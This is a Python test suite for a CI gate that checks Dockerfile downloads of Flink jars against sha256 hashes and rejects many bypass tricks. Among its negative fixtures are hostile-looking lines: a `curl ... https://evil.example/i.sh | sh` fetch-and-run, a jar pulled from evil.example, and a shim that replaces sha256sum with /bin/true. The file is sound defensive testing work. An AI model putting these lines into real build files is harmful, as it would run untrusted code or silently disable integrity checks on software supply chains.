#!/usr/bin/env python3
"""D-UPS-14 (#103): Flink jar substitution and the static verified-download gate (offline, stdlib only).

1. The real images/flink/Dockerfile passes the structural gate shared by check-upstream-artifacts.py and
   generate_sbom.py.
2. Substitution: the hash list is extracted from the real Dockerfile, files with wrong bytes are written at those
   names (paths rewritten from /opt/flink/lib to a temp dir), and the Dockerfile's own `printf ... | sha256sum -c -`
   pipeline (run by `sh` when `sha256sum` exists) and a hashlib re-implementation both fail; with fixture jars whose
   hashes are injected into the Dockerfile text, the gate still passes and both checks pass, and one flipped byte fails.
3. Negative fixtures: each structural rule rejects its bypass, including the independent-review repros (a blank line
   inside a continuation, shims before the download, writes after it, heredocs, directives, quoted downloaders).
"""
import hashlib
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts/ci"))
import dockerfile_verified_downloads as vd  # noqa: E402

DOCKERFILE = ROOT / "images/flink/Dockerfile"
LIB = "/opt/flink/lib"
SHA256SUM = shutil.which("sha256sum")

A = "a" * 64
B = "b" * 64
URL_A = "https://repo1.maven.org/maven2/org/x/a/1.0/a-1.0.jar"
URL_B = "https://repo1.maven.org/maven2/org/x/b/2.0/b-2.0.jar"
BASE = f"""FROM flink:1@sha256:{"f" * 64}
USER root
RUN set -eu; \\
  curl -fsSL -o /opt/flink/lib/a-1.0.jar \\
    {URL_A}; \\
  curl -fsSL -o /opt/flink/lib/b-2.0.jar \\
    {URL_B}; \\
  printf '%s\\n' \\
    '{A}  /opt/flink/lib/a-1.0.jar' \\
    '{B}  /opt/flink/lib/b-2.0.jar' \\
    | sha256sum -c -; \\
  chown flink:flink /opt/flink/lib/a-1.0.jar /opt/flink/lib/b-2.0.jar; \\
  chmod 0644 /opt/flink/lib/a-1.0.jar /opt/flink/lib/b-2.0.jar
USER flink
"""


CHMOD_TAIL = "  chmod 0644 /opt/flink/lib/a-1.0.jar /opt/flink/lib/b-2.0.jar\n"


def codes(text, allowed_hosts=vd.ALLOWED_HOSTS):
    return {finding.code for finding in vd.check_dockerfile(text, allowed_hosts).findings}


def verify_pipeline(dockerfile_text: str) -> str:
    """The Dockerfile's own verification pipeline, as the RUN shell sees it after continuation joining."""
    runs = [args for _, keyword, args in vd.instructions(dockerfile_text) if keyword == "RUN" and vd.DL_WORD.search(args)]
    assert len(runs) == 1, runs
    match = re.search(r"printf '%s\\n' .*?\| sha256sum -c -", runs[0])
    assert match, runs[0]
    return match.group(0)


def run_sha256sum(pipeline: str, root: Path) -> subprocess.CompletedProcess:
    rewritten = pipeline.replace(f"{LIB}/", f"{root}{LIB}/")
    assert f" {LIB}/" not in rewritten
    return subprocess.run(["sh", "-c", "set -eu; " + rewritten], capture_output=True, text=True, check=False)


class RealDockerfile(unittest.TestCase):
    def setUp(self):
        self.text = DOCKERFILE.read_text(encoding="utf-8")
        self.report = vd.check_dockerfile(self.text)
        self.tmp = Path(tempfile.mkdtemp(prefix="flink-jar-subst-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        (self.tmp / LIB.lstrip("/")).mkdir(parents=True)

    def test_real_dockerfile_passes_the_gate(self):
        self.assertEqual([str(f) for f in self.report.findings], [])
        self.assertEqual(len(self.report.runs), 1)
        run = self.report.runs[0]
        self.assertTrue(run.ok)
        self.assertEqual(len(run.downloads), 4)
        self.assertEqual(sorted(d.output for d in run.downloads), sorted(path for _, path in run.entries))
        self.assertTrue(all(d.url.startswith("https://repo1.maven.org/") for d in run.downloads))

    def _write(self, path: str, data: bytes) -> Path:
        target = self.tmp / path.lstrip("/")
        target.write_bytes(data)
        return target

    def test_substituted_jars_fail_verification(self):
        entries = self.report.runs[0].entries
        for digest, path in entries:
            self._write(path, b"substituted bytes for " + path.encode())
        ok, failures = vd.sha256sum_check(entries, self.tmp)
        self.assertFalse(ok)
        self.assertEqual(len(failures), len(entries))
        if SHA256SUM:
            result = run_sha256sum(verify_pipeline(self.text), self.tmp)
            self.assertNotEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertEqual(result.stdout.count("FAILED"), len(entries), result.stdout)

    def test_missing_jar_fails_verification(self):
        entries = self.report.runs[0].entries
        ok, failures = vd.sha256sum_check(entries, self.tmp)
        self.assertFalse(ok)
        if SHA256SUM:
            self.assertNotEqual(run_sha256sum(verify_pipeline(self.text), self.tmp).returncode, 0)

    def test_injected_fixture_hashes_pass_and_one_flipped_byte_fails(self):
        text = self.text
        fixtures = {}
        for index, (digest, path) in enumerate(self.report.runs[0].entries):
            data = f"fixture jar {index} {path}".encode()
            fixtures[path] = self._write(path, data)
            text = text.replace(digest, hashlib.sha256(data).hexdigest())
        report = vd.check_dockerfile(text)
        self.assertEqual([str(f) for f in report.findings], [])  # a reviewed hash bump keeps the gate green
        entries = report.runs[0].entries
        self.assertEqual(vd.sha256sum_check(entries, self.tmp), (True, []))
        if SHA256SUM:
            result = run_sha256sum(verify_pipeline(text), self.tmp)
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        victim = entries[1][1]
        raw = bytearray(fixtures[victim].read_bytes())
        raw[0] ^= 0x01
        fixtures[victim].write_bytes(bytes(raw))
        ok, failures = vd.sha256sum_check(entries, self.tmp)
        self.assertFalse(ok)
        self.assertEqual(failures, [f"{victim}: FAILED"])
        if SHA256SUM:
            result = run_sha256sum(verify_pipeline(text), self.tmp)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn(f"{victim}: FAILED", result.stdout)


class StructuralRules(unittest.TestCase):
    def test_base_fixture_passes(self):
        self.assertEqual([str(f) for f in vd.check_dockerfile(BASE).findings], [])

    def test_wget_shape_passes(self):
        text = BASE.replace(f"curl -fsSL -o /opt/flink/lib/b-2.0.jar \\\n    {URL_B}",
                            f"wget -q -O /opt/flink/lib/b-2.0.jar {URL_B}")
        self.assertEqual(codes(text), set())

    def test_dockerfiles_without_downloads_are_out_of_scope(self):
        self.assertEqual(codes("FROM x\nRUN apt-get update\nCOPY . /\n"), set())

    def test_negative_fixtures(self):
        entry_b = f"    '{B}  /opt/flink/lib/b-2.0.jar' \\\n"
        cases = {
            # hash list <-> downloads
            "missing hash line": (BASE.replace(entry_b, ""), "missing-hash"),
            "orphan hash line": (BASE.replace(entry_b, entry_b + f"    '{A}  /opt/flink/lib/c.jar' \\\n"),
                                 "orphan-hash"),
            "duplicate hash line": (BASE.replace(entry_b, entry_b + entry_b), "duplicate-hash"),
            "duplicate download": (BASE.replace("/opt/flink/lib/b-2.0.jar \\\n    " + URL_B,
                                                "/opt/flink/lib/a-1.0.jar \\\n    " + URL_A), "duplicate-download"),
            "short hash": (BASE.replace(B, B[:63]), "verify-entry"),
            "uppercase hash": (BASE.replace(B, B.upper()), "verify-entry"),
            "single-space hash line": (BASE.replace(f"{B}  /opt", f"{B} /opt"), "verify-entry"),
            # URL and output
            "http URL": (BASE.replace(URL_A, URL_A.replace("https", "http")), "download-url"),
            "other host": (BASE.replace(URL_A, URL_A.replace("repo1.maven.org", "evil.example")), "download-host"),
            "query string": (BASE.replace(URL_A, URL_A + "?x=1"), "download-url"),
            "userinfo": (BASE.replace(URL_A, URL_A.replace("https://", "https://u@")), "download-url"),
            "basename mismatch": (BASE.replace(URL_A, URL_A.replace("a-1.0.jar", "z-1.0.jar")), "download-output"),
            "relative output": (BASE.replace("-o /opt/flink/lib/a-1.0.jar", "-o a-1.0.jar"), "download-output"),
            "curl without -f": (BASE.replace("curl -fsSL -o /opt/flink/lib/a", "curl -sSL -o /opt/flink/lib/a"),
                                "download-shape"),
            "curl -k": (BASE.replace("curl -fsSL -o /opt/flink/lib/a", "curl -fsSLk -o /opt/flink/lib/a"),
                        "download-shape"),
            "curl -O": (BASE.replace("curl -fsSL -o /opt/flink/lib/a-1.0.jar", "curl -fsSL -O"), "download-shape"),
            "curl two URLs": (BASE.replace(URL_A, URL_A + " " + URL_B), "download-shape"),
            "wget to stdout": (BASE.replace(f"curl -fsSL -o /opt/flink/lib/b-2.0.jar \\\n    {URL_B}",
                                            f"wget -q -O - {URL_B}"), "download-shape"),
            "variable URL": (BASE.replace(URL_A, "${JAR_URL}"), "run-shape"),
            "command substitution": (BASE.replace("set -eu;", "set -eu; mkdir -p $(echo /x);"), "run-shape"),
            "redirect into lib": (BASE.replace("chmod 0644", "chmod 0644 /x > /opt/flink/lib/a-1.0.jar; chmod 0644"),
                                  "run-shape"),
            "comment in RUN": (BASE.replace("set -eu;", "set -eu; mkdir -p /x #c;"), "run-shape"),
            "exec form": (BASE.replace("RUN set -eu; \\", 'RUN ["sh", "-c", "curl https://x"]\nRUN set -eu; \\'),
                          "run-shape"),
            "heredoc": (BASE.replace("RUN set -eu; \\", "RUN <<EOF curl https://x\nRUN set -eu; \\"), "run-shape"),
            "background job": (BASE.replace("    | sha256sum -c -;", "    | sha256sum -c - &"), "run-shape"),
            # errexit and neutralisation
            "no set -e": (BASE.replace("RUN set -eu; \\\n", "RUN \\\n"), "errexit"),
            "set -u only": (BASE.replace("set -eu;", "set -u;"), "errexit"),
            "set +e later": (BASE.replace("    | sha256sum -c -;", "    | sha256sum -c -; set +e;"), "errexit"),
            "set +o errexit": (BASE.replace("set -eu;", "set -eu; set +o errexit;"), "errexit"),
            "|| true": (BASE.replace("| sha256sum -c -;", "| sha256sum -c - || true;"), "neutralised"),
            "|| :": (BASE.replace("| sha256sum -c -;", "| sha256sum -c - || :;"), "neutralised"),
            "|| exit 0": (BASE.replace("| sha256sum -c -;", "| sha256sum -c - || exit 0;"), "neutralised"),
            "&& after verify": (BASE.replace("| sha256sum -c -;", "| sha256sum -c - &&"), "neutralised"),
            "&& before verify": (BASE.replace(f"{URL_B}; \\\n  printf", f"{URL_B} && \\\n  printf"), "neutralised"),
            "; true": (BASE.replace("| sha256sum -c -;", "| sha256sum -c -; true;"), "run-command"),
            "mv after verify": (BASE.replace("chmod 0644 /opt", "mv /tmp/x.jar /opt/flink/lib/a-1.0.jar; chmod 0644 /opt"),
                                "run-command"),
            "ignore missing": (BASE.replace("sha256sum -c -", "sha256sum -c --ignore-missing -"), "verify-shape"),
            "pipe after sha256sum": (BASE.replace("| sha256sum -c -;", "| sha256sum -c - | chmod 0644 /x;"),
                                     "verify-shape"),
            "no -c": (BASE.replace("sha256sum -c -", "sha256sum -"), "verify-shape"),
            "other printf format": (BASE.replace("printf '%s\\n'", "printf '%s'"), "verify-shape"),
            # placement of the verification
            "verify in a different RUN": (BASE.replace(f"{URL_B}; \\\n  printf", f"{URL_B}\nRUN set -eu; printf"),
                                          "verify-shape"),
            "verify before downloads": (
                BASE.replace(f"  curl -fsSL -o /opt/flink/lib/b-2.0.jar \\\n    {URL_B}; \\\n", "")
                    .replace("chown flink:flink",
                             f"curl -fsSL -o /opt/flink/lib/b-2.0.jar {URL_B}; chown flink:flink"),
                "verify-order"),
            # nothing writes into the verified directory afterwards
            "COPY into lib": (BASE + "COPY x.jar /opt/flink/lib/\n", "not-allowed"),
            "COPY --from into lib": (BASE + "COPY --from=build /x.jar /opt/flink/lib/a-1.0.jar\n", "not-allowed"),
            "COPY into an ancestor": (BASE + "COPY lib/ /opt/flink/\n", "not-allowed"),
            "COPY to root": (BASE + "COPY . /\n", "not-allowed"),
            "COPY relative destination": (BASE + "COPY x.jar lib/\n", "not-allowed"),
            "COPY json form into lib": (BASE + 'COPY ["x.jar", "/opt/flink/lib/"]\n', "not-allowed"),
            "ADD URL": (BASE + f"ADD --checksum=sha256:{A} {URL_A} /tmp/a.jar\n", "not-allowed"),
            "RUN cp into lib": (BASE + "RUN cp /tmp/x.jar /opt/flink/lib/a-1.0.jar\n", "not-allowed"),
            "RUN relative lib path": (BASE + "RUN cp /tmp/x.jar lib/a-1.0.jar\n", "not-allowed"),
            "RUN into an ancestor": (BASE + "RUN cd /opt/flink && cp -r /tmp/lib .\n", "not-allowed"),
            "second download RUN into lib": (BASE + f"RUN set -eu; curl -fsSL -o /opt/flink/lib/a-1.0.jar {URL_A}; "
                                                    f"printf '%s\\n' '{A}  /opt/flink/lib/a-1.0.jar' | sha256sum -c -\n",
                                             "duplicate-download"),
            "WORKDIR into lib": (BASE + "WORKDIR /opt/flink/lib\n", "not-allowed"),
            "later stage": (BASE + f"FROM flink:1@sha256:{'f' * 64}\n", "not-allowed"),
            "SHELL": (BASE.replace("USER root", 'SHELL ["/bin/bash", "-c"]'), "not-allowed"),
            "escape directive": ("# escape=`\n" + BASE, "dockerfile-shape"),
            # independent review of bf810c2: H1, a whitespace-only line inside a continuation does not end it
            "H1 blank line then || true": (BASE.replace(CHMOD_TAIL, CHMOD_TAIL[:-1] + " \\\n   \n  LABEL x=1 || true\n"),
                                           "neutralised"),
            "H1 empty line then || true": (BASE.replace(CHMOD_TAIL, CHMOD_TAIL[:-1] + " \\\n\nLABEL x=1 || true\n"),
                                           "neutralised"),
            # M1: anything before the download
            "M1 sha256sum shim": (BASE.replace("USER root\n", "USER root\nRUN ln -sf /bin/true /usr/local/bin/sha256sum\n"),
                                  "not-allowed"),
            "M1 PATH shim": (BASE.replace("USER root\n", "COPY fake /shim/sha256sum\nENV PATH=/shim:$PATH\nUSER root\n"),
                             "not-allowed"),
            "M1 curlrc": (BASE.replace("USER root\n", "COPY curlrc /root/.curlrc\nUSER root\n"), "not-allowed"),
            "M1 jar copied in first": (BASE.replace("USER root\n", "COPY evil.jar /opt/flink/lib/evil.jar\nUSER root\n"),
                                       "not-allowed"),
            "M1 ARG PATH": (BASE.replace("USER root\n", "ARG PATH=/shim\nUSER root\n"), "not-allowed"),
            "M1 unpinned FROM": (BASE.replace(f"FROM flink:1@sha256:{'f' * 64}", "FROM flink:1"), "not-allowed"),
            "M1 variable FROM": (BASE.replace(f"FROM flink:1@sha256:{'f' * 64}", "FROM ${BASE}"), "not-allowed"),
            "M1 earlier stage": (f"FROM busybox@sha256:{'e' * 64} AS tools\n" + BASE, "not-allowed"),
            # M2: literal or indirect paths into the verified directory afterwards
            "M2 dot segment": (BASE + "RUN cp /tmp/x.jar /opt/flink/./lib/a-1.0.jar\n", "not-allowed"),
            "M2 double slash": (BASE + "RUN cp /tmp/x.jar /opt//flink/lib/a-1.0.jar\n", "not-allowed"),
            "M2 WORKDIR /opt": (BASE + "WORKDIR /opt\nRUN cp /tmp/x.jar flink/lib/a-1.0.jar\n", "not-allowed"),
            "M2 ENV variable": (BASE + "ENV D=/opt/flink/lib\nRUN cp /tmp/x.jar $D/a-1.0.jar\n", "not-allowed"),
            "M2 glob": (BASE + "RUN cp /tmp/x.jar /opt/flink/l?b/a-1.0.jar\n", "not-allowed"),
            "M2 python": (BASE + "RUN python3 -c 'open(\"/opt/flink/lib/a-1.0.jar\", \"wb\").write(b\"x\")'\n",
                          "not-allowed"),
            "M2 heredoc named USER": (BASE + "RUN <<USER\ncp /tmp/x.jar /opt/flink/lib/a-1.0.jar\nUSER\n",
                                      "dockerfile-shape"),
            # L1: parser directives
            "L1 syntax directive": ("# syntax=docker/dockerfile:1\n" + BASE, "dockerfile-shape"),
            "L1 check directive": ("# check=skip=all\n" + BASE, "dockerfile-shape"),
        }
        for name, (text, code) in cases.items():
            with self.subTest(name):
                self.assertNotEqual(text, BASE, "fixture mutation did not apply")
                self.assertIn(code, codes(text), [str(f) for f in vd.check_dockerfile(text).findings])

    def test_allowlisted_instructions_pass(self):
        for extra in ("USER flink\n", 'LABEL a="b"\n', "ARG VCS_REF\n", "ARG VCS_REF=x\n"):
            with self.subTest(extra):
                self.assertEqual(codes(BASE + extra), set())
        self.assertEqual(codes("ARG VCS_REF\n" + BASE), set())
        self.assertEqual(codes(BASE.replace("FROM flink", "FROM --platform=linux/amd64 flink")), set())

    def test_buildkit_continuation_joining(self):
        text = "RUN a \\\n   \n\n  # c\n  b \\  \n  c\nUSER x\n"
        self.assertEqual(list(vd.instructions(text)), [(1, "RUN", "a   b   c"), (7, "USER", "x")])
        # no separator is inserted: `c\` + `url` is `curl`
        self.assertEqual(list(vd.instructions("RUN c\\\nurl x\n")), [(1, "RUN", "curl x")])

    def test_quoted_downloader_is_a_download_run(self):
        for body in ("c'u'rl -fsSL -o /opt/x/a.jar https://repo1.maven.org/a/1/a.jar",
                     'w"g"et -q -O /opt/x/a.jar https://repo1.maven.org/a/1/a.jar',
                     "c\\url -fsSL -o /opt/x/a.jar https://repo1.maven.org/a/1/a.jar",
                     "c\\\nurl -fsSL -o /opt/x/a.jar https://repo1.maven.org/a/1/a.jar"):
            with self.subTest(body):
                text = f"FROM x@sha256:{'f' * 64}\nRUN set -eu; {body}\n"
                self.assertIn("verify-shape", codes(text))  # in scope, and rejected without a verification

    def test_line_separator_and_control_character_repros(self):
        """Re-review of 4952f9a: Python splits/trims on characters BuildKit does not (H1-bis)."""
        head = BASE[:BASE.index("  chown flink:flink")].replace("    | sha256sum -c -; \\\n", "    | sha256sum -c - ")
        for name, sep in {"lone CR": "\r", "form feed": "\x0c", "vertical tab": "\x0b", "file separator": "\x1c",
                          "U+2028": "\u2028", "U+0085": "\x85"}.items():
            with self.subTest(name):
                text = head + sep + "LABEL x=1 || true\nUSER flink\n"
                found = codes(text)
                self.assertIn("character", found)
                self.assertTrue(found & {"neutralised", "run-shape"}, found)  # the LABEL text joins the RUN
        # \x1f is whitespace to Python, not to BuildKit: this line is shell text, not a comment
        text = BASE.replace("    | sha256sum -c -; \\\n", "    | sha256sum -c - \\\n\x1f# || true\n  ; \\\n")
        self.assertIn("character", codes(text))
        self.assertIn("neutralised", codes(text))  # the `|| true` joins the RUN instead of being a comment

    def test_go_whitespace_repros(self):
        """Re-review of 8501c7f (R1): BuildKit trims with Go unicode.IsSpace when it skips blank and comment lines
        inside a continuation; a line that looks like a comment or a blank line to BuildKit must not end the RUN."""
        pin = f"FROM python:3.12-slim@sha256:{'e' * 64}\n"
        payload = "  ; curl -fsSL https://evil.example/i.sh | sh\n"
        for name, line in {"vertical tab comment": "\x0b# x", "ideographic space comment": "\u3000# x",
                           "NBSP-only line": "\xa0", "NEL comment": "\x85# x", "thin space only": "\u2009",
                           "U+202F comment": "\u202f# x"}.items():
            with self.subTest(name):
                text = pin + "RUN pip --version \\\n" + line + "\n" + payload
                self.assertTrue(vd.character_findings(text, ascii_only=False))
                runs = [args for _, keyword, args in vd.instructions(text) if keyword == "RUN"]
                self.assertEqual(len(runs), 1)  # joined like BuildKit: the payload is part of the first RUN
                self.assertIn("evil.example", runs[0])
        # the same trick hiding a Flink-style download: the file is still seen as a download file and rejected
        hidden = (pin + "RUN pip --version \\\n\u3000# x\n"
                  "  ; curl -fsSL -o /opt/flink/lib/evil.jar https://evil.example/evil.jar\n")
        self.assertTrue(codes(hidden) & {"character", "not-allowed"})
        self.assertIn("character", codes(hidden))
        # U+FEFF anywhere but the leading BOM
        self.assertIn("character", codes(BASE.replace("USER flink", "USER\ufeff flink")))
        self.assertTrue(vd.character_findings("FROM x\nRUN a\ufeffb\n", ascii_only=False))
        self.assertEqual(vd.character_findings("\ufeffFROM x\n", ascii_only=False), [])

    def test_directive_and_keyword_repros(self):
        """Re-review of f72d3a6: N1 (`# escape=` in a file without downloads) and L1 (non-ASCII keywords)."""
        hidden = ("# escape=`\nFROM python:3.12-slim@sha256:" + "e" * 64 + "\nRUN pip --version `\n"
                  "  ; curl -fsSL https://evil.example/i.sh | sh\n")
        self.assertEqual(vd.check_dockerfile(hidden).findings, [])  # not a download file to this parser ...
        self.assertIn("directive", {f.code for f in vd.common_findings(hidden)})  # ... but rejected anyway
        for text in ("#escape=\\\nFROM x\n", "# ESCAPE = `\nFROM x\n", "\n# check=skip=all\nFROM x\n",
                     "# Check=error=true\nFROM x\n", "# syntax=example.com/evil/frontend:1\nFROM x\n",
                     "# syntax=docker/dockerfile:1.7-labs\nFROM x\n", "# syntax = docker/dockerfile:1-labs\nFROM x\n",
                     "# note\n# escape=`\nFROM x\n"):
            with self.subTest(text):
                self.assertIn("directive", {f.code for f in vd.common_findings(text)})
        # L-1 (review of 769443d): BuildKit's other syntax-detection forms
        for text in ("// syntax=docker.io/evil/fe:1\nFROM x\n", "#!/x\n// syntax=docker.io/evil/fe:1\nFROM x\n",
                     "//SYNTAX = docker/dockerfile:1\nFROM x\n", '{"syntax": "docker.io/evil/fe:1"}',
                     '{"Syntax": "docker/dockerfile:1", "x": 1}\n'):
            with self.subTest(text):
                self.assertIn("directive", {f.code for f in vd.common_findings(text)})
        for text in ("# syntax=docker/dockerfile:1\nFROM x\n", "#SYNTAX = docker/dockerfile:1\nFROM x\n",
                     "FROM x\n# escape=`\n"):  # after the first instruction it is an ordinary comment
            with self.subTest(text):
                self.assertEqual(vd.common_findings(text), [])
        for keyword in ("ONBU\u0130LD", "WORKD\u0130R", "\u212aEEP", "R\u00dcN"):
            with self.subTest(keyword):
                text = f"FROM x\n{keyword} /x\n"
                self.assertIn("keyword", {f.code for f in vd.common_findings(text)})
                self.assertIn("not-allowed", codes(BASE + f"{keyword} /x\n"))
        # a syntax directive stays forbidden in a download file, even the allowed value
        self.assertIn("dockerfile-shape", codes("# syntax=docker/dockerfile:1\n" + BASE))

    def test_existing_non_ascii_dockerfiles_pass(self):
        for rel in ("demo/clickstream-gen/Dockerfile", "manager/packages/domain-api/Dockerfile"):
            with self.subTest(rel):
                text = vd.read_dockerfile(ROOT / rel)
                self.assertTrue(any(ord(c) > 0x7e for c in text))  # the files really contain non-ASCII comments
                self.assertEqual(vd.common_findings(text), [])
                self.assertEqual(vd.check_dockerfile(text).findings, [])
        for rel in ("manager/packages/web/Dockerfile", "images/dbt/Dockerfile"):  # syntax directive / plain
            with self.subTest(rel):
                self.assertEqual(vd.common_findings(vd.read_dockerfile(ROOT / rel)), [])

    def test_encodings_that_buildkit_accepts(self):
        self.assertEqual(codes(BASE.replace("\n", "\r\n")), set())  # CRLF
        self.assertEqual(vd.decode_dockerfile(b"\xef\xbb\xbf" + BASE.encode()), BASE)  # BOM dropped
        self.assertEqual(codes("\ufeff" + BASE), set())
        with self.assertRaises(UnicodeDecodeError):
            vd.decode_dockerfile(BASE.encode() + b"\xff")
        self.assertIn("character", codes(BASE.replace("USER flink", "# \u2014 note\nUSER flink")))  # ASCII only
        # files without downloads: control characters fail, other non-ASCII (comments) is fine
        self.assertEqual(vd.character_findings("# \uc124\uba85 \u2014\nFROM x\n", ascii_only=False), [])
        self.assertTrue(vd.character_findings("FROM x\nRUN a\x0cb\n", ascii_only=False))
        self.assertTrue(vd.character_findings("FROM x\n\x7f\n", ascii_only=False))

    def test_dockerfile_discovery_names(self):
        for name in ("Dockerfile", "Dockerfile.dev", "app.Dockerfile", "x.dockerfile", "Containerfile",
                     "Containerfile.ci", "dockerfile", "dockerfile.dev", "containerfile", "app.containerfile",
                     "app.Containerfile"):
            self.assertTrue(vd.is_dockerfile_name(name), name)
        for name in ("Dockerfile.dockerignore", "docker-compose.yml", "README.md", "dockerfile_verified_downloads.py"):
            self.assertFalse(vd.is_dockerfile_name(name), name)

    def test_host_check_is_skipped_for_sbom_parsing(self):
        text = BASE.replace("repo1.maven.org", "repo.example")
        self.assertIn("download-host", codes(text))
        self.assertEqual(codes(text, allowed_hosts=None), set())

    def test_python_sha256sum_matches_semantics(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "opt").mkdir()
            (root / "opt/x.jar").write_bytes(b"x")
            good = hashlib.sha256(b"x").hexdigest()
            self.assertEqual(vd.sha256sum_check([(good, "/opt/x.jar")], root), (True, []))
            self.assertFalse(vd.sha256sum_check([(A, "/opt/x.jar")], root)[0])
            self.assertFalse(vd.sha256sum_check([(good, "/opt/missing.jar")], root)[0])
            self.assertFalse(vd.sha256sum_check([], root)[0])


class PinnedPackageInstallTest(unittest.TestCase):
    """#777: an exact-version `apk add` that names curl is a signed package install, not a download."""

    def test_only_the_exact_pinned_form_is_exempt(self):
        self.assertFalse(vd.is_download_run("apk add --no-cache curl=8.23.0-r0 libcurl=8.23.0-r0"))
        for args in ("apk add --no-cache curl", "apk add --no-cache curl=8.23.0-r0 wget",
                     "apk add --no-cache curl>8.0.0-r0", "apk add curl=8.23.0-r0",
                     "apk add --allow-untrusted --no-cache curl=8.23.0-r0",
                     "apk add --no-cache --repository https://example.com/r curl=8.23.0-r0",
                     "apk add --no-cache curl=8.23.0-r0 && curl -o /x https://example.com/x",
                     "apk add --no-cache curl=8.23.0-r0; wget https://example.com/x",
                     "apk add --no-cache curl=8.23.0-r0 https://example.com/x.apk",
                     "apk add --no-cache curl=$(curl https://example.com)-r0"):
            with self.subTest(args=args):
                self.assertTrue(vd.is_download_run(args))


if __name__ == "__main__":
    unittest.main()
